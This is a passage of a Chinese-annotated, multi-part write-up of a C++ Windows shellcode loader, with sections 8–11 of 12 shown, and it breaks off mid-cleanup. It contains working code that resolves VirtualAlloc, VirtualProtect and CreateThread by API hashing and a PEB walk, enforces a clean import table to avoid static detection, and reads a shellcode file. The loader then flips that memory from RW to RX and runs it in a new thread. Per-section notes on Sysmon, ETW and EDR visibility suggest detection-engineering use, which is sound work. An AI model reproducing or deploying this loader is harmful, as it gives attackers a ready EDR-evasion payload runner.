    const auto* exp = reinterpret_cast<const IMAGE_EXPORT_DIRECTORY*>(base + edd.VirtualAddress);
    // NumberOfFunctions 必须 >0，NumberOfNames <= NumberOfFunctions，并设绝对上限防死循环
    if (!exp->NumberOfFunctions || exp->NumberOfFunctions > kMaxExportEntries ||
        exp->NumberOfNames > exp->NumberOfFunctions || exp->NumberOfNames > kMaxExportEntries) return false;
    uint64_t fnBytes = static_cast<uint64_t>(exp->NumberOfFunctions) * sizeof(DWORD);
    uint64_t nameBytes = static_cast<uint64_t>(exp->NumberOfNames) * sizeof(DWORD);
    uint64_t ordBytes = static_cast<uint64_t>(exp->NumberOfNames) * sizeof(WORD);
    if (!rvaSpanValid(exp->AddressOfFunctions, fnBytes, imageSize)) return false;
    if (exp->NumberOfNames && (!rvaSpanValid(exp->AddressOfNames, nameBytes, imageSize) ||
                               !rvaSpanValid(exp->AddressOfNameOrdinals, ordBytes, imageSize))) return false;
    v.base = base; v.imageSize = imageSize; v.expRva = edd.VirtualAddress; v.expSize = edd.Size; v.dir = exp;
    v.funcs = reinterpret_cast<const DWORD*>(base + exp->AddressOfFunctions);
    v.names = reinterpret_cast<const DWORD*>(base + exp->AddressOfNames);
    v.ords = reinterpret_cast<const WORD*>(base + exp->AddressOfNameOrdinals);
    return true;
}
// isForwarderRva 判断 EAT 取出的 RVA 是否落在导出目录数据目录区间内（是则为转发字符串而非代码）。
bool isForwarderRva(const ExportView& v, DWORD rva) {
    return rva >= v.expRva && (rva - v.expRva) < v.expSize;
}
// lookupByHash 逐个计算导出名哈希与目标比对；命中后经 ordinals[i] 取 EAT 下标并输出非零函数 RVA。
bool lookupByHash(const ExportView& v, uint32_t targetHash, DWORD& outRva) {
    uintptr_t imageEnd = reinterpret_cast<uintptr_t>(v.base) + v.imageSize;
    for (DWORD i = 0; i < v.dir->NumberOfNames; ++i) {
        DWORD nameRva = v.names[i];
        if (!rvaSpanValid(nameRva, 1, v.imageSize)) continue;  // 单个坏名字跳过，继续扫其余项
        size_t len = 0;
        const BYTE* namePtr = v.base + nameRva;
        if (!boundedStringLen(namePtr, imageEnd, 512, len) || len == 0) continue;
        ++g_namesHashed;  // 遥测对照计数：本进程实际做了一次导出名哈希
        if (hashAnsiN(reinterpret_cast<const char*>(namePtr), len, kHashAlgo) != targetHash) continue;
        WORD ordIdx = v.ords[i];  // 注意用 ordinals[i] 索引 EAT，而非直接用循环下标 i
        if (ordIdx >= v.dir->NumberOfFunctions) return false;  // 序号越界说明导出表异常
        DWORD funcRva = v.funcs[ordIdx];
        if (!funcRva) return false;  // 空洞或未分配导出槽不当有效地址返回
        outRva = funcRva;
        return true;
    }
    return false;
}
// lookupByOrdinal 处理按序号导出（包括 NumberOfNames==0 的无名字导出）；序号范围是 [Base, Base+NumberOfFunctions)。
bool lookupByOrdinal(const ExportView& v, uint32_t ordinal, DWORD& outRva) {
    if (ordinal < v.dir->Base) return false;
    uint64_t idx = static_cast<uint64_t>(ordinal) - v.dir->Base;  // 导出序号先减 Base 才是 EAT 下标
    if (idx >= v.dir->NumberOfFunctions) return false;
    DWORD rva = v.funcs[idx];
    if (!rva) return false;
    outRva = rva;
    return true;
}
```
条件：见卡头前提；`mod` 必须是已通过 Windows 加载器或 `LoadLibraryExW` 映射到当前进程的模块基址（`MEM_IMAGE`），不能是磁盘文件原始字节缓冲区；解析期间目标模块不得被其他线程卸载。
检测/噪声：本段按模块名循环读取导出目录与名称字符串并做纯 CPU 哈希运算——这正是清单所述「内存中循环读取导出表」的特征点；纯读已映射映像页通常只表现为内存读访问与指令执行，不产生 Sysmon 事件，用户态钩子/ETW 或 EDR 遥测若监测导出表访问或 API 解析行为才可见（具体取决于厂商采集点）。每次匹配哈希递增 `g_namesHashed` 供自检与自产日志核对。

### 8. 转发字符串解析与递归哈希/序号解析

本段实现转发字符串语法解析 `parseForwarder`（支持 `DLL.Name`、`DLL.#27` 以及模块名带 `.dll.` 的写法）和递归解析核心 `resolveInternal`：命中普通导出直接返回 `模块基址 + funcRva`；命中转发导出则在导出目录范围内做有界读取，解析目标 DLL 与目标名或序号，先查已加载模块、必要时以 `loadFlags=0` 正常 `LoadLibraryExW` 加载目标，再递归解析（深度最多 8 跳）。外层 `resolveExportChecked` 统一把「未找到」映射为 `E_NOT_FOUND`（1）、「结构越界/转发环/非法转发串」映射为 `E_VERIFY`（3），并用 `VirtualQuery` 核对解析地址已提交、记录 `image_backed`。

```cpp
// API哈希解析加载器.cpp 第 8/12 段：转发字符串解析与递归哈希/序号解析
// isSafeModulePart 限制转发目标 DLL 短名只含普通文件名字符，防止损坏字符串变成任意路径。
bool isSafeModulePart(const std::string& m) {
    if (m.empty() || m.size() > 64 || m.find("..") != std::string::npos) return false;
    for (unsigned char c : m) {
        bool ok = (c >= 'A' && c <= 'Z') || (c >= 'a' && c <= 'z') || (c >= '0' && c <= '9') ||
                  c == '.' || c == '_' || c == '-';
        if (!ok) return false;
    }
    return true;
}
// parseForwarder 解析 NUL 前的 n 字节转发文本；输出模块短名 dllOut、是否按序号 byOrd、序号或函数名。
bool parseForwarder(const char* s, size_t n, std::string& dllOut, bool& byOrd, uint32_t& ordOut, std::string& fnOut) {
    byOrd = false; ordOut = 0; fnOut.clear(); dllOut.clear();
    if (!s || n < 4 || n > 256) return false;
    for (size_t i = 0; i < n; ++i) {
        unsigned char c = static_cast<unsigned char>(s[i]);
        if (c < 0x21 || c > 0x7E) return false;  // 转发串应全为可打印非空格 ASCII
    }
    // 优先识别 ".dll."，兼容 "FOO.dll.Bar" 写法；否则以第一个 '.' 分隔模块名与函数部分
    size_t restOff = std::string::npos;
    std::string whole(s, n);
    for (size_t i = 0; i + 5 <= n; ++i) {
        if (whole[i] == '.' && lowerAscii(static_cast<uint8_t>(whole[i + 1])) == 'd' &&
            lowerAscii(static_cast<uint8_t>(whole[i + 2])) == 'l' &&
            lowerAscii(static_cast<uint8_t>(whole[i + 3])) == 'l' && whole[i + 4] == '.') {
            dllOut = whole.substr(0, i); restOff = i + 5; break;
        }
    }
    if (restOff == std::string::npos) {
        size_t dot = whole.find('.');
        if (dot == std::string::npos) return false;
        dllOut = whole.substr(0, dot); restOff = dot + 1;
    }
    if (!isSafeModulePart(dllOut) || restOff >= n) return false;
    if (s[restOff] == '#') {
        // "#27" 按序号转发：# 后须为纯十进制数字且序号 <= 65535（WORD 序号范围）
        uint32_t val = 0;
        if (n - restOff - 1 == 0 || n - restOff - 1 > 5) return false;
        for (size_t i = restOff + 1; i < n; ++i) {
            char c = s[i];
            if (c < '0' || c > '9') return false;
            val = val * 10u + static_cast<uint32_t>(c - '0');
            if (val > 65535u) return false;
        }
        byOrd = true; ordOut = val;
        return true;
    }
    fnOut = whole.substr(restOff);
    return !fnOut.empty();
}
// resolveInternal 递归解析导出哈希或序号；普通未命中返回 nullptr 且 verifyFault=false，结构/转发错误置 true。
PVOID resolveInternal(HMODULE mod, uint32_t targetHash, bool byOrdinal, uint32_t ordinal,
                      int depth, bool& verifyFault) {
    if (!mod || depth > kMaxForwardDepth) { verifyFault = true; return nullptr; }  // 超深说明转发成环或表异常
    ExportView v{};
    if (!openExportView(mod, v)) { verifyFault = true; return nullptr; }
    DWORD funcRva = 0;
    bool found = byOrdinal ? lookupByOrdinal(v, ordinal, funcRva) : lookupByHash(v, targetHash, funcRva);
    if (!found) return nullptr;  // 目标哈希/序号不在本模块：普通未命中
    if (!isForwarderRva(v, funcRva))
        return reinterpret_cast<PVOID>(reinterpret_cast<ULONG_PTR>(mod) + funcRva);  // 非转发：基址 + RVA 即 VA
    // 转发分支：funcRva 指向导出目录区间内的 ASCII 字符串，必须二次解析
    uintptr_t expEnd = reinterpret_cast<uintptr_t>(v.base) + v.expRva + v.expSize;
    uintptr_t fwdAddr = reinterpret_cast<uintptr_t>(v.base) + funcRva;
    size_t slen = 0;
    if (!boundedStringLen(reinterpret_cast<const BYTE*>(fwdAddr), expEnd, 260, slen) || !slen) {
        verifyFault = true; return nullptr;
    }
    std::string dllPart, fnPart;
    bool fwdByOrd = false;
    uint32_t fwdOrd = 0;
    if (!parseForwarder(reinterpret_cast<const char*>(fwdAddr), slen, dllPart, fwdByOrd, fwdOrd, fnPart)) {
        verifyFault = true; return nullptr;
    }
    std::string fwdDesc = fwdByOrd ? ("#" + std::to_string(fwdOrd)) : fnPart;
    emitLog(0, "DEBUG", "export.forward", 0, "forwarder hop: module=" + dllPart + ".dll target=" + fwdDesc);
    // 转发目标先按模块文件短名哈希走 PEB/GMH；尚未加载时用 flags=0 正常加载以完成依赖与 DllMain
    std::string fileName = dllPart + ".dll";
    std::wstring wfile = toWide(fileName);
    if (wfile.empty()) { verifyFault = true; return nullptr; }
    bool fb = false;
    HMODULE next = reinterpret_cast<HMODULE>(acquireModule(hashModuleAscii(fileName.c_str()), wfile,
                    fileName.c_str(), "auto", true, 0, fb));
    if (!next) return nullptr;  // 转发目标模块加载失败：上层按未找到处理
    uint32_t nextHash = fwdByOrd ? 0u : hashAnsiN(fnPart.data(), fnPart.size(), kHashAlgo);
    return resolveInternal(next, nextHash, fwdByOrd, fwdOrd, depth + 1, verifyFault);
}
// resolveExportChecked 包装一次按哈希解析：记录扫描计数与 image_backed 并写 api.resolve 日志，失败按类型抛异常。
PVOID resolveExportChecked(HMODULE mod, uint32_t targetHash, const char* label) {
    uint64_t before = g_namesHashed;
    bool verifyFault = false;
    PVOID p = resolveInternal(mod, targetHash, false, 0, 0, verifyFault);
    if (!p) {
        if (verifyFault) throw CardError(3, "E_VERIFY", std::string("export table/forwarder invalid for ") + label);
        throw CardError(1, "E_NOT_FOUND", std::string("export hash not resolved: ") + label);
    }
    MEMORY_BASIC_INFORMATION mbi{};
    // VirtualQuery 只读核对返回地址处于已提交页；image_backed=0 可提示 EAT 跳板/私有内存 hook
    if (VirtualQuery(p, &mbi, sizeof(mbi)) != sizeof(mbi) || mbi.State != MEM_COMMIT)
        throw CardError(3, "E_VERIFY", std::string("resolved address is not committed: ") + label);
    uint64_t scanned = g_namesHashed - before;
    bool imageBacked = (mbi.Type == MEM_IMAGE);
    emitLog(1, "INFO", "api.resolve", 0, std::string("resolved ") + label +
            " via hashed EAT; names_scanned=" + std::to_string(scanned) +
            " image_backed=" + (imageBacked ? "1" : "0"));
    return p;
}
```
条件：见卡头前提；`resolveInternal` 只沿已加载模块或系统可正常加载模块的导出表递归，模块名与转发串均做白名单/字符集约束；转发目标若需要系统目录解析，依赖 `LoadLibraryExW` 的已知系统模块搜索语义（目标串不带路径与扩展名分隔注入）。
检测/噪声：转发解析会让扫描覆盖多个模块（例如 kernel32 的转发项跳到 KernelBase 或 ntdll），因此「单次 API 解析扫描的模块数与导出名字节读取次数」会高于单模块直查；若目标模块原本未加载，`LoadLibraryExW(..., 0)` 会产生模块映像加载事件（Sysmon 7、ETW `ImageLoad`）并执行其 `DllMain`（初始化副作用仅限所加载的系统 DLL）。`export.forward` 为 DEBUG 自产日志，默认 INFO 级别下不输出。

### 9. 敏感导入审计与 API 解析链 `resolveApis`

本段先实现本进程导入表审计 `auditOwnImports`：读取自身 `IMAGE_DIRECTORY_ENTRY_IMPORT`，优先用 `OriginalFirstThunk`（INT）按 `IMAGE_IMPORT_BY_NAME` 名称比对 `GetProcAddress`、`VirtualAlloc`、`VirtualProtect`、`CreateThread` 四项，跳过按序号导入项；`requireCleanIat` 输出 `iat.checked` 并在发现敏感静态导入时拒绝运行（`E_VERIFY`，退出 3）。随后 `resolveApis` 严格按清单顺序依次解析 `VirtualAlloc` → `VirtualProtect` → `CreateThread`，再额外解析 `VirtualFree` 专供清理使用；`kernel32.dll` 本身按 `--module-mode` 定位，初始兜底失败抛 `E_NOT_FOUND`（退出 1）。

```cpp
// API哈希解析加载器.cpp 第 9/12 段：敏感导入审计与 resolveApis 解析链
// IatAudit 汇总本 EXE 导入表中的敏感函数命中情况与描述符/命名导入计数。
struct IatAudit {
    bool getProcAddress = false, virtualAlloc = false, virtualProtect = false, createThread = false;
    uint32_t modules = 0, namedImports = 0;
};
// nameIs 按精确长度与字节比较导出/导入名字符串；不依赖大小写折叠（导入名区分大小写）。
bool nameIs(const char* name, size_t len, const char* want) {
    size_t wlen = std::strlen(want);
    return len == wlen && std::memcmp(name, want, wlen) == 0;
}
// auditOwnImports 读取自身 PE 导入描述符与 INT/IAT，统计敏感静态导入；只读内存不写 IAT。
IatAudit auditOwnImports() {
    IatAudit r{};
    HMODULE self = GetModuleHandleW(nullptr);  // nullptr 取当前 EXE 基址（普通导入项，非敏感）
    if (!self) throw CardError(3, "E_VERIFY", "GetModuleHandleW(nullptr) failed");
    // EXE 可能没有导出表，因此这里直接做最小只读 DOS/NT 校验而不调用 openExportView
    const BYTE* base = reinterpret_cast<const BYTE*>(self);
    const auto* dos = reinterpret_cast<const IMAGE_DOS_HEADER*>(base);
    if (dos->e_magic != IMAGE_DOS_SIGNATURE || dos->e_lfanew < 0x40 || dos->e_lfanew > 0x100000)
        throw CardError(3, "E_VERIFY", "self image DOS header invalid");
    const auto* nt = reinterpret_cast<const IMAGE_NT_HEADERS64*>(base + dos->e_lfanew);
    DWORD imageSize = nt->OptionalHeader.SizeOfImage;
    if (nt->Signature != IMAGE_NT_SIGNATURE || nt->OptionalHeader.Magic != IMAGE_NT_OPTIONAL_HDR64_MAGIC ||
        !imageSize) throw CardError(3, "E_VERIFY", "self image NT header invalid");
    IMAGE_DATA_DIRECTORY idd = nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_IMPORT];
    if (!idd.VirtualAddress) return r;  // 完全没有导入目录
    if (!rvaSpanValid(idd.VirtualAddress, sizeof(IMAGE_IMPORT_DESCRIPTOR), imageSize))
        throw CardError(3, "E_VERIFY", "self import directory out of image bounds");
    const auto* desc = reinterpret_cast<const IMAGE_IMPORT_DESCRIPTOR*>(base + idd.VirtualAddress);
    uintptr_t imageEnd = reinterpret_cast<uintptr_t>(base) + imageSize;
    for (uint32_t m = 0; m < kMaxImportMods; ++m, ++desc) {
        if (reinterpret_cast<uintptr_t>(desc) + sizeof(*desc) > imageEnd) break;
        if (desc->Name == 0 && desc->FirstThunk == 0) break;  // 全零结束描述符
        ++r.modules;
        DWORD thunkRva = desc->OriginalFirstThunk ? desc->OriginalFirstThunk : desc->FirstThunk;
        if (!rvaSpanValid(thunkRva, sizeof(IMAGE_THUNK_DATA64), imageSize)) continue;
        const auto* thunk = reinterpret_cast<const IMAGE_THUNK_DATA64*>(base + thunkRva);
        for (uint32_t t = 0; t < 65536; ++t, ++thunk) {
            if (reinterpret_cast<uintptr_t>(thunk) + sizeof(*thunk) > imageEnd) break;
            uint64_t val = thunk->u1.Ordinal;
            if (!val) break;  // 0 结束 thunk 数组
            if (val & IMAGE_ORDINAL_FLAG64) continue;  // 按序号导入无名称字符串，跳过
            uint64_t ibnAddr = thunk->u1.AddressOfData;  // 先按 64 位原值比较，防截断回绕
            if (ibnAddr > imageSize || imageSize - ibnAddr < 3) continue;
            DWORD ibnRva = static_cast<DWORD>(ibnAddr);  // 2 字节 Hint + 至少 1 字符
            const char* name = reinterpret_cast<const char*>(base + ibnRva + 2);  // Name 偏移 = 2
            size_t len = 0;
            if (!boundedStringLen(reinterpret_cast<const BYTE*>(name), imageEnd, 512, len)) continue;
            ++r.namedImports;
            if (nameIs(name, len, "GetProcAddress")) r.getProcAddress = true;
            if (nameIs(name, len, "VirtualAlloc")) r.virtualAlloc = true;
            if (nameIs(name, len, "VirtualProtect")) r.virtualProtect = true;
            if (nameIs(name, len, "CreateThread")) r.createThread = true;
        }
    }
    return r;
}
// requireCleanIat 输出审计结果；任一敏感 API 出现在静态导入表即抛 E_VERIFY(3)，确保前提不被编译选项破坏。
void requireCleanIat() {
    IatAudit a = auditOwnImports();
    int sensitive = (a.getProcAddress ? 1 : 0) + (a.virtualAlloc ? 1 : 0) +
                    (a.virtualProtect ? 1 : 0) + (a.createThread ? 1 : 0);
    emitLog(sensitive ? 3 : 1, sensitive ? "ERROR" : "INFO", "iat.checked", sensitive ? 3 : 0,
            "own IAT checked: modules=" + std::to_string(a.modules) +
            " named=" + std::to_string(a.namedImports) + " sensitive=" + std::to_string(sensitive));
    if (sensitive) throw CardError(3, "E_VERIFY", "sensitive API found in static import table");
}
// resolveApis 严格按 VirtualAlloc、VirtualProtect、CreateThread 顺序动态解析，再解析清理用 VirtualFree。
ApiSet resolveApis(const Options& o) {
    bool fb = false;
    HMODULE k32 = reinterpret_cast<HMODULE>(acquireModule(kHashKernel32, L"kernel32.dll", "kernel32.dll",
                     o.moduleMode, true, DONT_RESOLVE_DLL_REFERENCES, fb));
    if (!k32) throw CardError(1, "E_NOT_FOUND", "kernel32.dll not found via PEB/GMH/LoadLibraryExW");
    ApiSet api{};
    // 顺序解析三个核心 API：每次独立语句，保证执行与日志顺序固定为清单给定顺序
    api.alloc = reinterpret_cast<FnVirtualAlloc>(resolveExportChecked(k32, kHashVirtualAlloc, "VirtualAlloc"));
    api.protect = reinterpret_cast<FnVirtualProtect>(resolveExportChecked(k32, kHashVirtualProtect, "VirtualProtect"));
    api.createThread = reinterpret_cast<FnCreateThread>(resolveExportChecked(k32, kHashCreateThread, "CreateThread"));
    // 第 4 个解析项只用于清理阶段 MEM_RELEASE 自有内存，同样不经静态导入
    api.free = reinterpret_cast<FnVirtualFree>(resolveExportChecked(k32, kHashVirtualFree, "VirtualFree"));
    return api;
}
```
条件：见卡头前提；`auditOwnImports` 要求编译器没有因库链接或优化把四个敏感函数塞进导入表（代码本身从不引用它们的静态符号，构建后用 `dumpbin /imports` 与 `--selftest` 双重确认）；若解析出的地址被外部 hook 改成私有内存跳板，`VirtualQuery` 仍显示已提交但 `image_backed=0`，程序只记录该事实、不强行拒绝。
检测/噪声：`requireCleanIat` 与 `resolveApis` 只读自身 IAT 与系统 DLL 导出表，不调用 `GetProcAddress`；对防守方而言，这正是「IAT 干净但进程内部实际拿到了 `VirtualAlloc`/`VirtualProtect`/`CreateThread` 指针」的窗口——EDR 的用户态函数指针解析行为分析、后续内存分配/保护切换遥测和自产 `api.resolve` 事件在此阶段产生交集。

### 10. `--selftest` 离线自检：合成转发/无名字序号表与真实只读解析

本段在不触碰真实载荷与可执行内存的前提下验证各分支：先对三个算法做独立公式交叉核对与模块名大小写折叠核对，再用对齐的本地 1024 字节合成导出视图测试「`ordinals[i]` 非循环下标」「转发 RVA 落在导出目录内并解析为 `KERNEL32.VirtualAlloc`」「EAT 空洞序号失败」「`NumberOfNames == 0` 无名字序号导出不可按名查但可按序号查」「非法转发串拒绝」；随后确认 PEB 找到 `kernel32.dll` 与 `ntdll.dll`，并调用 `resolveApis` 完成真实导出解析（只取指针、绝不调用它们）。自检失败抛 `E_VERIFY`（3），通过则打印 `selftest ok` 摘要并退出 0。

```cpp
// API哈希解析加载器.cpp 第 10/12 段：--selftest 离线自检与合成导出测试
// requireSelf 断言辅助：条件为假时抛 CardError(3,"E_VERIFY")，带明确断言名供 fatal.err 排查。
void requireSelf(bool cond, const char* what) {
    if (!cond) throw CardError(3, "E_VERIFY", std::string("selftest assertion failed: ") + what);
}
// runSyntheticSelftest 在栈/vector 本地缓冲区上验证三张表索引、转发判定与无名字序号导出分支，不改模块内存。
void runSyntheticSelftest() {
    std::vector<uint64_t> storage(128, 0);  // 1024 字节且 8 字节对齐；RVA 直接对应 vector 内偏移
    BYTE* mem = reinterpret_cast<BYTE*>(storage.data());
    const DWORD expRva = 64, expSize = 512;  // 导出目录区间 [64, 576)
    auto* dir = reinterpret_cast<IMAGE_EXPORT_DIRECTORY*>(mem + expRva);
    dir->Base = 10; dir->NumberOfFunctions = 3; dir->NumberOfNames = 2;
    dir->AddressOfFunctions = 256; dir->AddressOfNames = 320; dir->AddressOfNameOrdinals = 360;
    auto* funcs = reinterpret_cast<DWORD*>(mem + 256);
    auto* names = reinterpret_cast<DWORD*>(mem + 320);
    auto* ords = reinterpret_cast<WORD*>(mem + 360);
    // EAT 设计：index0 普通 RVA 0x800；index1 空洞 0；index2 指向导出目录内 RVA 120 的转发串
    funcs[0] = 0x800; funcs[1] = 0; funcs[2] = 120;
    names[0] = 400; names[1] = 420;  // AlphaFunc 映射 EAT[2]（转发），BetaFunc 映射 EAT[0]（普通）
    ords[0] = 2; ords[1] = 0;
    std::memcpy(mem + 400, "AlphaFunc", 10); std::memcpy(mem + 420, "BetaFunc", 9);
    std::memcpy(mem + 120, "KERNEL32.VirtualAlloc", 22);  // 120..141，不与 64..103 的目录结构重叠
    ExportView v{}; v.base = mem; v.imageSize = 1024; v.expRva = expRva; v.expSize = expSize;
    v.dir = dir; v.funcs = funcs; v.names = names; v.ords = ords;
    DWORD rva = 0;
    // 用 ordinals[i] 索引 EAT 验证：i=0 命中 AlphaFunc 却取到 funcs[2]=120，而非 funcs[0]
    requireSelf(lookupByHash(v, hashAscii("AlphaFunc"), rva) && rva == 120, "AlphaFunc ordinal index");
    requireSelf(isForwarderRva(v, rva), "forwarder RVA in export directory range");
    // 解析该转发字符串：目标模块 KERNEL32、按名 VirtualAlloc
    size_t flen = 0;
    requireSelf(boundedStringLen(mem + rva, reinterpret_cast<uintptr_t>(mem) + expRva + expSize, 260, flen),
                "bounded forwarder length");
    std::string dll, fn; bool byOrd = false; uint32_t ordVal = 0;
    requireSelf(parseForwarder(reinterpret_cast<const char*>(mem + rva), flen, dll, byOrd, ordVal, fn) &&
                dll == "KERNEL32" && !byOrd && fn == "VirtualAlloc", "parse DLL.Name forwarder");
    requireSelf(lookupByHash(v, hashAscii("BetaFunc"), rva) && rva == 0x800 && !isForwarderRva(v, rva),
                "BetaFunc normal RVA");
    // 序号与空洞分支：序号 = Base + ordIdx（12 = 10+2 指向转发项；11 = 10+1 是空洞）
    requireSelf(lookupByOrdinal(v, 12, rva) && rva == 120, "ordinal 12 lookup");
    requireSelf(!lookupByOrdinal(v, 11, rva) && !lookupByOrdinal(v, 5, rva), "ordinal hole and below Base");
    // NumberOfNames==0 表示只有序号导出：names/ords 置空也不访问，按名必未命中、按序号仍成功
    IMAGE_EXPORT_DIRECTORY noNamesDir = *dir; noNamesDir.NumberOfNames = 0;
    ExportView vOrd = v; vOrd.dir = &noNamesDir; vOrd.names = nullptr; vOrd.ords = nullptr;
    requireSelf(!lookupByHash(vOrd, hashAscii("BetaFunc"), rva), "ordinal-only export has no name entry");
    requireSelf(lookupByOrdinal(vOrd, 10, rva) && rva == 0x800, "ordinal-only export resolves by ordinal");
    // 直接覆盖 #ordinal 转发与两类非法转发串；不写进合成表也可验证解析器边界
    requireSelf(parseForwarder("NTDLL.#123", std::strlen("NTDLL.#123"), dll, byOrd, ordVal, fn) &&
                dll == "NTDLL" && byOrd && ordVal == 123, "parse DLL.#ordinal forwarder");
    requireSelf(!parseForwarder("NoDotForwarder", std::strlen("NoDotForwarder"), dll, byOrd, ordVal, fn),
                "reject forwarder without dot");
    requireSelf(!parseForwarder("..\\evil.Func", std::strlen("..\\evil.Func"), dll, byOrd, ordVal, fn),
                "reject path-like forwarder dll");
}
// runSelftest 汇总全部只读断言并返回 D02 退出码 0；不读 shellcode、不分配页、不改保护、不创建线程。
int runSelftest(const Options& o) {
    emitLog(1, "INFO", "selftest.begin", 0, "read-only selftest started; no payload or executable allocation");
    // 用独立内联公式交叉核对 hashAnsiN，避免同一函数自我比较流于形式
    const char* s = "VirtualAlloc"; size_t n = std::strlen(s);
    uint32_t refDjb = 5381u, refRor = 0u, refFnv = 0x811C9DC5u;
    for (size_t i = 0; i < n; ++i) {
        uint32_t c = static_cast<unsigned char>(s[i]);
        refDjb = refDjb * 33u + c;
        refRor = ((refRor >> 13) | (refRor << 19)) + c;
        refFnv = (refFnv ^ c) * 16777619u;
    }
    requireSelf(hashAnsiN(s, n, HashAlgo::Djb2) == refDjb, "djb2 formula cross-check");
    requireSelf(hashAnsiN(s, n, HashAlgo::Ror13) == refRor, "ror13 formula cross-check");
    requireSelf(hashAnsiN(s, n, HashAlgo::Fnv1a) == refFnv, "fnv1a formula cross-check");
    requireSelf(refDjb != refRor && refRor != refFnv && refDjb != refFnv, "three algorithm outputs differ");
    requireSelf(hashModuleAscii("KERNEL32.DLL") == kHashKernel32, "module hash case-insensitive");
    runSyntheticSelftest();
    // PEB 实走：kernel32 与 ntdll 应均存在；GMH 结果只作一致性参考（异常上下文由日志说明）
    PVOID pebK32 = findModulePeb(kHashKernel32), pebNtdll = findModulePeb(kHashNtdll);
    requireSelf(pebK32 != nullptr && pebNtdll != nullptr, "PEB finds kernel32 and ntdll");
    if (reinterpret_cast<PVOID>(GetModuleHandleW(L"kernel32.dll")) != pebK32)
        emitLog(2, "WARN", "selftest.begin", 0, "GMH and PEB kernel32 base differ; both checked non-null");
    // 真实导出解析：按指定顺序解析 4 个指针，绝不调用它们
    ApiSet api = resolveApis(o);
    requireSelf(api.alloc && api.protect && api.createThread && api.free, "four hashed API pointers non-null");
    emitLog(1, "INFO", "selftest.ok", 0, "selftest ok: hash_crosscheck=1 synthetic_forwarder=1 ordinal_only=1 resolved=4");
    std::printf("selftest ok: algo=%d resolved=4 iat_sensitive=0 synthetic_forwarder=1 ordinal_only=1 payload_untouched=1\n",
                static_cast<int>(kHashAlgo));
    return 0;
}
```
条件：见卡头前提；本段另要求当前为正常 Windows 进程（`ntdll.dll` 与 `kernel32.dll` 已由加载器映射），`--selftest` 不需要 `./payload/shellcode.bin` 存在，也不检查 `CSKF_SHELLCODE_FILE` 指向的文件是否存在（只做路径字符串格式校验）。
检测/噪声：自检只产生自身只读导出扫描、PEB 遍历、普通堆/vector 分配与 `stdout`/`stderr` 输出；不调用解析出的四个 API、不产生可执行 `MEM_PRIVATE` 页、不创建线程，因此是防守方安全复验机制与 IAT 假设的推荐入口。

### 11. 自备载荷读取、`RW → RX` 执行与 RAII 回滚

本段实现 `readPayload`（只接受 1 B–16 MiB、普通文件、可读字节精确读满）和 `runPayload`：用解析出的 `VirtualAlloc` 分配 `MEM_COMMIT | MEM_RESERVE` 的 `PAGE_READWRITE` 私有页，`memcpy` 后由解析出的 `VirtualProtect` 改为 `PAGE_EXECUTE_READ`（RX），调 `FlushInstructionCache` 后用解析出的 `CreateThread` 启动线程并等待 `timeoutMs`。`ExecGuard` 以 `pageIdle` 标志区分「无线程使用页、可安全释放」与「线程可能仍在运行」：正常退出、线程创建/保护切换失败抛异常时释放；超时则保留页与句柄给进程退出统一回收，避免释放运行中代码页。

```cpp
// API哈希解析加载器.cpp 第 11/12 段：自备载荷读取、RW->RX 执行与 RAII 回滚
// throwFileError 把文件 Win32 错误统一映射到 D02 退出码与短码；[[noreturn]] 表明只抛异常不返回。
[[noreturn]] void throwFileError(const char* what, DWORD e) {
    if (e == ERROR_FILE_NOT_FOUND || e == ERROR_PATH_NOT_FOUND)
        throw CardError(1, "E_NOT_FOUND", std::string(what) + ": file not found");
    if (e == ERROR_ACCESS_DENIED || e == ERROR_NOACCESS)
        throw CardError(4, "E_PERM", std::string(what) + ": access denied");
    throw CardError(2, "E_INTERNAL", std::string(what) + ": " + winErr(e));
}
// readPayload 按最终 shellcode_file 路径读取自备原始字节；长度须在 1 B..16 MiB，不解析也不执行文件内代码之外的内容。
std::vector<BYTE> readPayload(const std::string& pathUtf8) {
    std::wstring w = toWide(pathUtf8);
    if (w.empty()) throw CardError(1, "E_ARG", "shellcode_file is not valid UTF-8");
    DWORD attr = GetFileAttributesW(w.c_str());
    if (attr != INVALID_FILE_ATTRIBUTES && (attr & FILE_ATTRIBUTE_DIRECTORY))
        throw CardError(1, "E_ARG", "shellcode_file is a directory");
    HANDLE h = CreateFileW(w.c_str(), GENERIC_READ, FILE_SHARE_READ, nullptr, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr);
    if (h == INVALID_HANDLE_VALUE) throwFileError("CreateFileW shellcode", GetLastError());
    HandleGuard hg(h);
    LARGE_INTEGER sz{};
    if (!GetFileSizeEx(h, &sz)) throwFileError("GetFileSizeEx shellcode", GetLastError());
    if (sz.QuadPart <= 0 || sz.QuadPart > kMaxPayloadBytes)
        throw CardError(3, "E_VERIFY", "shellcode size must be 1..16777216 bytes");
    std::vector<BYTE> buf(static_cast<size_t>(sz.QuadPart));  // 16 MiB 上限内堆分配，失败由 main 兜底
    size_t off = 0;
    while (off < buf.size()) {
        DWORD got = 0, want = static_cast<DWORD>(std::min<size_t>(buf.size() - off, 65536));
        if (!ReadFile(h, buf.data() + off, want, &got, nullptr)) throwFileError("ReadFile shellcode", GetLastError());
        if (!got) throw CardError(3, "E_VERIFY", "shellcode shrank while reading");
        off += got;
    }
    emitLog(1, "INFO", "payload.read", 0, "self-supplied shellcode read from local file",
            nullptr, static_cast<long long>(buf.size()));  // 只记长度，不记载荷字节或地址
    return buf;
}
// ExecGuard 管理本进程载荷页与线程句柄；pageIdle=true 表示没有运行中线程引用该页，此时才可安全 VirtualFree。
struct ExecGuard {
    const ApiSet& api;
    LPVOID base = nullptr;
    HANDLE thread = nullptr;
    SIZE_T bytes = 0;
    bool pageIdle = true;
    explicit ExecGuard(const ApiSet& a) : api(a) {}
    ExecGuard(const ExecGuard&) = delete;
    ExecGuard& operator=(const ExecGuard&) = delete;
    ~ExecGuard() { cleanup(false); }
    // cleanup 正常路径或析构兜底：线程已退出（或本就无线程）才关闭句柄并 MEM_RELEASE 整区。
    void cleanup(bool logFree) noexcept {
        if (thread) {
            // 若线程仍在运行则不强杀、不关句柄、不释放代码页，留给进程退出由 OS 回收
            if (pageIdle || WaitForSingleObject(thread, 0) == WAIT_OBJECT_0) {
                CloseHandle(thread); thread = nullptr; pageIdle = true;
            }
        }
        if (base && pageIdle) {
            BOOL ok = api.free(base, 0, MEM_RELEASE);  // MEM_RELEASE 要求 size=0 且 base 为分配起始地址
            if (ok) {
